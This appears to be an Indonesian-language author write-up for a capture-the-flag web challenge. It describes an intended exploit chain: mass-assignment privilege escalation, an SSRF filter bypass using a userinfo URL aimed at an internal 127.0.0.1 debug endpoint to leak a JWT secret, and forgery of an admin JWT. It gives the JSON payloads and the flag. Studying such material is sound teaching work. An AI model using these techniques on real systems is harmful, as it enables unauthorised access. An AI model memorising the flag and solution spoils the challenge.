# Author Writeup - BukaPuasa Notes (Hard)

## Ringkas

Challenge ini menguji chain klasik-modern:

1. Mass Assignment untuk naik dari `user` ke `editor`.
2. SSRF bypass via userinfo host trick.
3. Leak `JWT_SECRET` dari target internal.
4. JWT forgery claim `role=admin` untuk baca flag.

## Langkah Intended Solve

1. Register + login akun biasa.
2. `PUT /api/profile` dengan body JSON berisi `"role":"editor"`.
3. `POST /api/import` ke URL:

`http://bukapuasa-notes.id@127.0.0.1:7001/debug/env`

4. Dari response `preview`, ekstrak `JWT_SECRET`.
5. Sign JWT HS256 sendiri dengan claim role admin.
6. Akses `/admin/flag-hard` memakai cookie `token=<jwt-forged>`.

## Kenapa Ini Hard

- Peserta harus chaining 3 bug, bukan single point exploit.
- Ada fake-hardening (`domain includes check`) yang menipu.
- Harus paham bahwa admin gate membaca claim role dari token.

## Known Intended Payload

Profile update:

```json
{"role":"editor","bio":"gas import"}
```

Import URL:

```json
{"url":"http://bukapuasa-notes.id@127.0.0.1:7001/debug/env"}
```

## Flag

`RAMADHANCTF{b10_404_j4d1_3d1t0r_ssrf_7001_jw7_999_ngabubur1t}`
